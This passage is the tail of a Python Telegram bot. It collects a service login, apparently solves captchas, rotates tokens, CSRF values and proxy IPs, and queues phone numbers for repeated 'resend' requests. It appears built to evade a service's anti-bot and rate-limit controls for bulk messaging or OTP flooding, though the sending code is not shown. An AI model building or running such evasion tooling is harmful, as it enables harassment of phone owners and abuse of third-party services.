    if sd["state"] == STATE_AWAIT_RC:
        try:
            val = int(text)
            assert 1 <= val <= 50
            sd["resend_count"] = val
            sd["state"] = STATE_IDLE
            await update.message.reply_text(f"✅ RESEND_COUNT set to <b>{val}</b>", parse_mode="HTML")
        except Exception:
            await update.message.reply_text("❌ Send a number between 1 and 50.")
        return

    if sd["state"] == STATE_AWAIT_RW:
        try:
            val = int(text)
            assert 10 <= val <= 300
            sd["resend_wait"] = val
            sd["state"] = STATE_IDLE
            await update.message.reply_text(f"✅ RESEND_WAIT set to <b>{val}s</b>", parse_mode="HTML")
        except Exception:
            await update.message.reply_text("❌ Send a number between 10 and 300.")
        return

    # ── Custom Proxy / IP input ───────────────────────────────────────────────
    if sd["state"] == STATE_AWAIT_PROXY:
        url, mode, label = _parse_proxy_input(text)
        sd["proxy_mode"]  = mode
        sd["proxy_url"]   = url
        sd["proxy_label"] = label
        sd["proxy_ip"]    = ""
        sd["state"]       = STATE_IDLE
        _apply_proxy(sd)
        wait_msg = await update.message.reply_text("⏳ <i>Testing proxy IP…</i>", parse_mode="HTML")
        ip = await loop.run_in_executor(EXECUTOR, lambda: _check_proxy_ip(sd))
        await wait_msg.edit_text(
            f"✅ <b>Proxy Updated!</b>\n\n"
            f"🔗 <b>Proxy:</b> <code>{label}</code>\n"
            f"🌍 <b>Live IP:</b> <code>{ip}</code>",
            parse_mode="HTML",
        )
        await _show_menu(context.bot, uid, update.message.chat_id, sd)
        return

    # ── Login flow ────────────────────────────────────────────────────────────
    if sd["state"] == STATE_AWAIT_EMAIL:
        sd["email"] = text
        sd["state"] = STATE_AWAIT_PASSWORD
        await update.message.reply_text(
            f"📧 Email: <code>{text}</code>\n\nNow enter your <b>Password:</b>",
            parse_mode="HTML",
        )
        return

    if sd["state"] == STATE_AWAIT_PASSWORD:
        sd["password"] = text
        sd["state"]    = STATE_IDLE

        msg = await update.message.reply_text(
            "⏳ <b>Logging in…</b>\n<i>Solving captcha, please wait…</i>",
            parse_mode="HTML",
        )

        ok, detail = await loop.run_in_executor(EXECUTOR, lambda: _do_login(sd))

        if not ok:
            await update.message.reply_text(
                f"❌ <b>Login Failed!</b>\n\n{detail}\n\n"
                "• Try toggling <b>Flight Mode ON → OFF</b> 10 times\n"
                "• Then send /start to retry.",
                parse_mode="HTML",
            )
            return

        # Rotate + CSRF after successful login
        await loop.run_in_executor(EXECUTOR, lambda: _rotate_tokens(sd))
        await loop.run_in_executor(EXECUTOR, lambda: _get_csrf(sd))
        sd["logged_in"] = True

        await update.message.reply_text(
            f"✅ <b>Login Successful!</b>\n{detail}\n👤 <code>{sd['email']}</code>",
            parse_mode="HTML",
        )
        await _show_menu(context.bot, uid, update.message.chat_id, sd)
        return

    # ── Numbers input (explicit OR auto-detected in chat) ─────────────────────
    if sd["state"] == STATE_AWAIT_NUMBERS or (sd["state"] == STATE_IDLE and sd.get("logged_in")):
        detected_count, added = _queue_numbers(sd, text)
        if sd["state"] == STATE_AWAIT_NUMBERS or detected_count > 0:
            sd["state"] = STATE_IDLE
            if detected_count == 0:
                await update.message.reply_text("❌ No valid numbers found. Send with country code (e.g. <code>213XXXXXXXXX</code>).", parse_mode="HTML")
                return
            await update.message.reply_text(
                f"📥 <b>Detected {detected_count} numbers</b>\n"
                f"✅ <b>Added to queue:</b> {len(added)}\n"
                f"📋 <b>Total in queue:</b> {len(sd['numbers'])}",
                parse_mode="HTML",
            )
            if not sd.get("running"):
                await _show_menu(context.bot, uid, update.message.chat_id, sd)


# ─── FILE HANDLER ──────────────────────────────────────────────────────────────
async def receive_file(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)

    if sd["state"] != STATE_AWAIT_NUMBERS and not (sd["state"] == STATE_IDLE and sd.get("logged_in")):
        return

    doc = update.message.document
    if not doc.file_name.endswith(".txt"):
        await update.message.reply_text("❌ Send a .txt file please.")
        return

    file    = await doc.get_file()
    content = (await file.download_as_bytearray()).decode("utf-8", errors="ignore")

    detected_count, added = _queue_numbers(sd, content)
    sd["state"] = STATE_IDLE
    await update.message.reply_text(
        f"📥 <b>Detected {detected_count} numbers in file</b>\n"
        f"✅ <b>Added to queue:</b> {len(added)}\n"
        f"📋 <b>Total in queue:</b> {len(sd['numbers'])}",
        parse_mode="HTML",
    )
    if not sd.get("running"):
        await _show_menu(context.bot, uid, update.message.chat_id, sd)


# ─── MAIN ──────────────────────────────────────────────────────────────────────
async def _post_init(app: Application) -> None:
    """Register bot slash commands so typing '/' shows all commands automatically."""
    await app.bot.set_my_commands([
        BotCommand("start",    "Login / Main panel & restart"),
        BotCommand("settings", "Set RESEND_COUNT & RESEND_WAIT"),
        BotCommand("proxy",    "Manage Proxy / Rotate IP / Check IP"),
    ])


def main() -> None:
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .concurrent_updates(True)
        .connection_pool_size(64)
        .pool_timeout(30.0)
        .post_init(_post_init)
        .build()
    )

    app.add_handler(CommandHandler("start",    cmd_start))
    app.add_handler(CommandHandler("settings", cmd_settings))
    app.add_handler(CommandHandler("proxy",    cmd_proxy))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, receive_text))
    app.add_handler(MessageHandler(filters.Document.ALL, receive_file))

    print("[+] Bot is live. Listening…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
